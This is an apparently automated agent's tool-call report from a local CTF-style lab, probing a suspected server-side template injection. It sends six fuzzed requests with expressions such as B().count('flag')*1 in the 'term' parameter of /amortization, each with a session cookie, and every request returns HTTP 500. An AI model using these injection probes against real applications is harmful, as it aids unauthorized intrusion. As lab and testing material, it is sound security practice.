# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3MpPvaf9nOvJQeeQYbO28WnMDH0
- **Identifier**: flag_prefix_probe

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 10
delay-seconds: 0
form: {}
fuzztag: true
headers:
    Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y
https: auto
include-code: "200"
max-body-size: 60
max-requests: 20
method: GET
packet: "GET /amortization?term={{params(expr)}} HTTP/1.1\r\nHost: 127.0.0.1:32821\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y\r\n\r\n"
query: {}
redirect-times: 3
runtime_id: 326d78c4-b98f-40f4-a763-4dcab48a57e7
timeout: 10
variables:
    expr:
        - B().count(%27flag%27)*1
        - B().count(%27FLAG%27)*1
        - B().count(%27CTF%27)*1
        - B().count(%27ctf%27)*1
        - B().count(%27f%27)*1
        - B().count(%27f%20%27)*1
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 6,
  "items": [
    {
      "artifact_error": null,
      "body_size": 265,
      "duration_ms": 45,
      "filter_reason": "not-in-include-code",
      "filtered": true,
      "https": false,
      "idx": 1,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/amortization?term=B().count(%27flag%27)*1",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /amortization?term=B().count(%27flag%27)*1 HTTP/1.1\r\nHost: 127.0.0.1:32821\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 153,
      "request_truncated": false,
      "response": "HTTP/1.1 500 INTERNAL SERVER ERROR\r\nDate: Mon, 30 Nov 2026 13:19:28 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 265\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e500 Internal Server Error\u003c/title\u003e\n\u003ch1\u003eInternal Server Error\u003c/h1\u003e\n\u003cp\u003eThe server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.\u003c/p\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-111088672.txt",
      "response_preview": "HTTP/1.1 500 INTERNAL SERVER ERROR\r\nDate: Mon, 30 Nov 2026 1",
      "response_received": true,
      "response_size": 516,
      "response_truncated": false,
      "status_code": 500,
      "transport_error": null,
      "url": "http://127.0.0.1:32821/amortization?term=B().count(%27flag%27)*1"
    },
    {
      "artifact_error": null,
      "body_size": 265,
      "duration_ms": 58,
      "filter_reason": "not-in-include-code",
      "filtered": true,
      "https": false,
      "idx": 2,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/amortization?term=B().count(%27FLAG%27)*1",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /amortization?term=B().count(%27FLAG%27)*1 HTTP/1.1\r\nHost: 127.0.0.1:32821\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 153,
      "request_truncated": false,
      "response": "HTTP/1.1 500 INTERNAL SERVER ERROR\r\nDate: Mon, 30 Nov 2026 13:19:28 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 265\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e500 Internal Server Error\u003c/title\u003e\n\u003ch1\u003eInternal Server Error\u003c/h1\u003e\n\u003cp\u003eThe server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.\u003c/p\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2074523775.txt",
      "response_preview": "HTTP/1.1 500 INTERNAL SERVER ERROR\r\nDate: Mon, 30 Nov 2026 1",
      "response_received": true,
      "response_size": 516,
      "response_truncated": false,
      "status_code": 500,
      "transport_error": null,
      "url": "http://127.0.0.1:32821/amortization?term=B().count(%27FLAG%27)*1"
    },
    {
      "artifact_error": null,
      "body_size": 265,
      "duration_ms": 71,
      "filter_reason": "not-in-include-code",
      "filtered": true,
      "https": false,
      "idx": 3,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/amortization?term=B().count(%27CTF%27)*1",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /amortization?term=B().count(%27CTF%27)*1 HTTP/1.1\r\nHost: 127.0.0.1:32821\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 152,
      "request_truncated": false,
      "response": "HTTP/1.1 500 INTERNAL SERVER ERROR\r\nDate: Mon, 30 Nov 2026 13:19:28 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 265\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e500 Internal Server Error\u003c/title\u003e\n\u003ch1\u003eInternal Server Error\u003c/h1\u003e\n\u003cp\u003eThe server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.\u003c/p\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1091628110.txt",
      "response_preview": "HTTP/1.1 500 INTERNAL SERVER ERROR\r\nDate: Mon, 30 Nov 2026 1",
      "response_received": true,
      "response_size": 516,
      "response_truncated": false,
      "status_code": 500,
      "transport_error": null,
      "url": "http://127.0.0.1:32821/amortization?term=B().count(%27CTF%27)*1"
    },
    {
      "artifact_error": null,
      "body_size": 265,
      "duration_ms": 76,
      "filter_reason": "not-in-include-code",
      "filtered": true,
      "https": false,
      "idx": 4,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/amortization?term=B().count(%27ctf%27)*1",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /amortization?term=B().count(%27ctf%27)*1 HTTP/1.1\r\nHost: 127.0.0.1:32821\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 152,
      "request_truncated": false,
      "response": "HTTP/1.1 500 INTERNAL SERVER ERROR\r\nDate: Mon, 30 Nov 2026 13:19:28 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 265\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e500 Internal Server Error\u003c/title\u003e\n\u003ch1\u003eInternal Server Error\u003c/h1\u003e\n\u003cp\u003eThe server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.\u003c/p\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-462354235.txt",
      "response_preview": "HTTP/1.1 500 INTERNAL SERVER ERROR\r\nDate: Mon, 30 Nov 2026 1",
      "response_received": true,
      "response_size": 516,
      "response_truncated": false,
      "status_code": 500,
      "transport_error": null,
      "url": "http://127.0.0.1:32821/amortization?term=B().count(%27ctf%27)*1"
    },
    {
      "artifact_error": null,
      "body_size": 265,
      "duration_ms": 63,
      "filter_reason": "not-in-include-code",
      "filtered": true,
      "https": false,
      "idx": 5,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/amortization?term=B().count(%27f%27)*1",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /amortization?term=B().count(%27f%27)*1 HTTP/1.1\r\nHost: 127.0.0.1:32821\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 150,
      "request_truncated": false,
      "response": "HTTP/1.1 500 INTERNAL SERVER ERROR\r\nDate: Mon, 30 Nov 2026 13:19:28 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 265\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e500 Internal Server Error\u003c/title\u003e\n\u003ch1\u003eInternal Server Error\u003c/h1\u003e\n\u003cp\u003eThe server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.\u003c/p\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2780543013.txt",
      "response_preview": "HTTP/1.1 500 INTERNAL SERVER ERROR\r\nDate: Mon, 30 Nov 2026 1",
      "response_received": true,
      "response_size": 516,
      "response_truncated": false,
      "status_code": 500,
      "transport_error": null,
      "url": "http://127.0.0.1:32821/amortization?term=B().count(%27f%27)*1"
    },
    {
      "artifact_error": null,
      "body_size": 265,
      "duration_ms": 68,
      "filter_reason": "not-in-include-code",
      "filtered": true,
      "https": false,
      "idx": 6,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/amortization?term=B().count(%27f%20%27)*1",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /amortization?term=B().count(%27f%20%27)*1 HTTP/1.1\r\nHost: 127.0.0.1:32821\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw12Ug.8tYgXxsTtulZy4iEtaYS0tUIM8Y\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 153,
      "request_truncated": false,
      "response": "HTTP/1.1 500 INTERNAL SERVER ERROR\r\nDate: Mon, 30 Nov 2026 13:19:28 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 265\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e500 Internal Server Error\u003c/title\u003e\n\u003ch1\u003eInternal Server Error\u003c/h1\u003e\n\u003cp\u003eThe server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.\u003c/p\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1719061253.txt",
      "response_preview": "HTTP/1.1 500 INTERNAL SERVER ERROR\r\nDate: Mon, 30 Nov 2026 1",
      "response_received": true,
      "response_size": 516,
      "response_truncated": false,
      "status_code": 500,
      "transport_error": null,
      "url": "http://127.0.0.1:32821/amortization?term=B().count(%27f%20%27)*1"
    }
  ],
  "mode": "multi",
  "output_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-3090722036.txt",
  "request_completed_count": 6,
  "request_count": 6,
  "request_sent_count": 6,
  "response_received_count": 6,
  "status_code_distribution": {
    "500": 6
  },
  "transport_error_count": 0
}

OBSERVATIONS:
[info] === HTTP FuzzTag multi-packet test: 6 requests, concurrent=10 ===
[info] [1/6] http://127.0.0.1:32821/amortization?term=B().count(%27flag%27)*1 -> status=500, body=265 bytes, duration=45ms, keyword=0, regexp=0 (valid=true), filtered=true, error=<nil>
[info] [2/6] http://127.0.0.1:32821/amortization?term=B().count(%27FLAG%27)*1 -> status=500, body=265 bytes, duration=58ms, keyword=0, regexp=0 (valid=true), filtered=true, error=<nil>
[info] [5/6] http://127.0.0.1:32821/amortization?term=B().count(%27f%27)*1 -> status=500, body=265 bytes, duration=63ms, keyword=0, regexp=0 (valid=true), filtered=true, error=<nil>
[info] [6/6] http://127.0.0.1:32821/amortization?term=B().count(%27f%20%27)*1 -> status=500, body=265 bytes, duration=68ms, keyword=0, regexp=0 (valid=true), filtered=true, error=<nil>
[info] [3/6] http://127.0.0.1:32821/amortization?term=B().count(%27CTF%27)*1 -> status=500, body=265 bytes, duration=71ms, keyword=0, regexp=0 (valid=true), filtered=true, error=<nil>
[info] [4/6] http://127.0.0.1:32821/amortization?term=B().count(%27ctf%27)*1 -> status=500, body=265 bytes, duration=76ms, keyword=0, regexp=0 (valid=true), filtered=true, error=<nil>
[info] Results saved to: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-3090722036.txt
[info] === Batch Request Summary ===
Total: 6, Sent: 6, Responses: 6, Filtered: 6, Transport errors: 0
Status distribution: map[500:6]

=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | /amortization?term=B().count(%27flag%27)*1 | 500 | 265 | 45ms | not-in-include-code
2 | /amortization?term=B().count(%27FLAG%27)*1 | 500 | 265 | 58ms | not-in-include-code
3 | /amortization?term=B().count(%27CTF%27)*1 | 500 | 265 | 71ms | not-in-include-code
4 | /amortization?term=B().count(%27ctf%27)*1 | 500 | 265 | 76ms | not-in-include-code
5 | /amortization?term=B().count(%27f%27)*1 | 500 | 265 | 63ms | not-in-include-code
6 | /amortization?term=B().count(%27f%20%27)*1 | 500 | 265 | 68ms | not-in-include-code

[info] multi-packet summary: requests=6, sent=6, responses=6, filtered=6, errors=0, status=map[500:6]


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/24_session_20261130_326d7/task_react-http12700132821certain_ssti_vu-3MpP54Ys/tool_calls/24_do_http_request_flag_prefix_probe/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/24_session_20261130_326d7/task_react-http12700132821certain_ssti_vu-3MpP54Ys/tool_calls/24_do_http_request_flag_prefix_probe/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/24_session_20261130_326d7/task_react-http12700132821certain_ssti_vu-3MpP54Ys/tool_calls/24_do_http_request_flag_prefix_probe/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/24_session_20261130_326d7/task_react-http12700132821certain_ssti_vu-3MpP54Ys/tool_calls/24_do_http_request_flag_prefix_probe/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/24_session_20261130_326d7/task_react-http12700132821certain_ssti_vu-3MpP54Ys/tool_calls/24_do_http_request_flag_prefix_probe/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/24_session_20261130_326d7/task_react-http12700132821certain_ssti_vu-3MpP54Ys/tool_calls/24_do_http_request_flag_prefix_probe/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/24_session_20261130_326d7/task_react-http12700132821certain_ssti_vu-3MpP54Ys/tool_calls/24_do_http_request_flag_prefix_probe/manifest.json)
